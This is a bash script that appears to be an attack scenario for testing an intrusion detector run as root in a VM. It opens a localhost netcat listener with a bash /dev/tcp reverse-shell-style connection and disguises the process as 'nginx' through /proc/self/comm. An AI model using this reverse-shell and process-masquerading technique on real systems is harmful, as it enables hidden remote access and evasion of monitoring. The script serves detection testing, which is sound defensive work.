#!/usr/bin/env bash
# Attack: the reverse shell of the reverse-shell scenario, but the shell shows
# the name of a web server instead of its own (both ends are on 127.0.0.1).
# Runs as root inside the VM. Expect: P5.
set -euo pipefail
cd /

if ! command -v nc >/dev/null 2>&1; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq netcat-openbsd >/dev/null
fi

rm -f /tmp/.driftkey-nc2 && mkfifo -m 600 /tmp/.driftkey-nc2
setsid nohup nc -lk 127.0.0.1 4445 <>/tmp/.driftkey-nc2 >/dev/null 2>&1 &
sleep 1
setsid nohup bash -c 'exec 3<>/dev/tcp/127.0.0.1/4445; echo nginx > /proc/self/comm; while read -r _ <&0; do :; done <&3 >&3 2>&3; : driftkey-renamed' </dev/null >/dev/null 2>&1 &
sleep 1
